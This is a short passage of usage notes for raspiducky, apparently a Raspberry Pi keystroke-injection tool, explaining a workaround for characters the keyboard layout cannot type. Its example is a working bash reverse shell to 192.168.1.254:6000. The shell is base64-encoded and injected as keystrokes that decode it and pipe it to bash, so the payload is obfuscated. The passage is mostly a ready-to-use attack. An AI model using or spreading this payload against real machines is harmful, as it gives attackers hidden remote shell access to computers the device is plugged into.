If you have problems when printing certain symbols try adjust your keyboard layout at:

      /etc/raspiducky/keyboard_layouts/current.py

Also, there is a workaround when a symbol can't be printed, just convert your string to base64, by example for run a reverse shell when you are unable to print **<** or **>** :

      bash -i >& /dev/tcp/192.168.1.254/6000 0>&1

You can:

      echo "bash -i >& /dev/tcp/192.168.1.254/6000 0>&1" | base64

And run that with raspiducky:

      STRING echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMjU0LzYwMDAgMD4mMQo= | base64 --decode | bash